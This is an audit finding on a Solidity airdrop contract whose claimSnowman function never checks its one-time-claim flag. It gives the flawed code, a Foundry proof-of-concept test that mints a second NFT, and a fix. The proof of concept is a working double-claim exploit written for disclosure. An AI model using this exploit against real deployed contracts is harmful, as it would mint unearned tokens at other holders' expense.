# 2 — High — `claimSnowman` Does Not Enforce One-Time Claim

**Title:**
SnowmanAirdrop.claimSnowman Does Not Enforce One-Time Claim Allowing Repeat Airdrop Claims

**Root + Impact:**
The claimed flag `s_hasClaimedSnowman` is written but never checked, so a whitelisted user can claim the NFT repeatedly by re-acquiring exactly 1 Snow, minting far more than the intended single NFT per user.

**Description:**
After a successful claim the receiver's Snow is burned (balance 0), but `s_hasClaimedSnowman[receiver] = true` is never used as a guard. The mapping is only read by the `getClaimStatus` view, so nothing prevents a second claim once the user again holds 1 Snow (e.g. via `buySnow(1)`, which has no per-user cooldown).

```solidity
// src/SnowmanAirdrop.sol
function claimSnowman(address receiver, bytes32[] calldata merkleProof, uint8 v, bytes32 r, bytes32 s)
    external
    nonReentrant
{
    if (receiver == address(0)) revert SA__ZeroAddress();
    if (i_snow.balanceOf(receiver) == 0) revert SA__ZeroAmount();
    if (!_isValidSignature(receiver, getMessageHash(receiver), v, r, s)) revert SA__InvalidSignature();

    uint256 amount = i_snow.balanceOf(receiver);
    bytes32 leaf = keccak256(bytes.concat(keccak256(abi.encode(receiver, amount))));
    if (!MerkleProof.verify(merkleProof, i_merkleRoot, leaf)) revert SA__InvalidProof();

    i_snow.safeTransferFrom(receiver, address(this), amount);
    @> s_hasClaimedSnowman[receiver] = true; // BUG: written but never checked before a claim
    emit SnowmanClaimedSuccessfully(receiver, amount);
    i_snowman.mintSnowman(receiver, amount);
}
```

**Risk:** Missing state guard / double-claim.
**Likelihood:** Repeatedly — a whitelisted user re-acquires exactly 1 Snow and submits a valid proof+signature again.
**Impact:** A single whitelisted address mints unlimited Snowmen instead of one, breaking the core airdrop invariant.

**Proof of Concept (Solidity — copy-paste ready):**
```solidity
// SPDX-License-Identifier: MIT
pragma solidity ^0.8.24;

import {Test} from "forge-std/Test.sol";
import {stdJson} from "forge-std/StdJson.sol";
import {Snow} from "../src/Snow.sol";
import {Snowman} from "../src/Snowman.sol";
import {SnowmanAirdrop} from "../src/SnowmanAirdrop.sol";
import {MockWETH} from "../src/mock/MockWETH.sol";

contract PoC is Test {
    using stdJson for string;
    Snow snow; Snowman snowman; SnowmanAirdrop airdrop; MockWETH weth;
    address alice; uint256 aliceKey; address satoshi;
    bytes32 root; bytes32[] proofAlice;

    function setUp() public {
        weth = new MockWETH();
        snow = new Snow(address(weth), 5, makeAddr("collector"));
        snowman = new Snowman("data:image/svg+xml;base64,xxx");
        string memory output = vm.readFile(string.concat(vm.projectRoot(), "/script/flakes/output.json"));
        root = output.readBytes32("[0].root");
        proofAlice = output.readBytes32Array("[0].proof");
        airdrop = new SnowmanAirdrop(root, address(snow), address(snowman));
        (alice, aliceKey) = makeAddrAndKey("alice");
        satoshi = makeAddr("satoshi");
    }
    function _mintOneSnow(address who) internal { vm.deal(who, 1000 ether); vm.prank(who); snow.buySnow{value: snow.s_buyFee()}(1); }
    function _approveAirdrop(address who) internal { vm.prank(who); snow.approve(address(airdrop), type(uint256).max); }
    function _sign(address who, uint256 key) internal returns (uint8 v, bytes32 r, bytes32 s) { (v, r, s) = vm.sign(key, airdrop.getMessageHash(who)); }

    function test_high_noClaimOnceGuard() public {
        _mintOneSnow(alice);
        _approveAirdrop(alice);
        (uint8 v, bytes32 r, bytes32 s) = _sign(alice, aliceKey);
        vm.prank(satoshi);
        airdrop.claimSnowman(alice, proofAlice, v, r, s);
        assertEq(snowman.balanceOf(alice), 1);

        // Re-acquire exactly 1 Snow and claim AGAIN (no once-guard blocks it)
        _mintOneSnow(alice);
        _approveAirdrop(alice);
        (v, r, s) = _sign(alice, aliceKey);
        vm.prank(satoshi);
        airdrop.claimSnowman(alice, proofAlice, v, r, s);
        assertEq(snowman.balanceOf(alice), 2); // impossible if one-time enforced
    }
}
```

**Recommended Mitigation (Solidity):**
```solidity
// src/SnowmanAirdrop.sol
error SA__AlreadyClaimed();

function claimSnowman(address receiver, bytes32[] calldata merkleProof, uint8 v, bytes32 r, bytes32 s)
    external
    nonReentrant
{
    if (receiver == address(0)) revert SA__ZeroAddress();
    @> if (s_hasClaimedSnowman[receiver]) revert SA__AlreadyClaimed(); // enforce one-time claim
    if (i_snow.balanceOf(receiver) == 0) revert SA__ZeroAmount();
    // ... rest unchanged
}
```
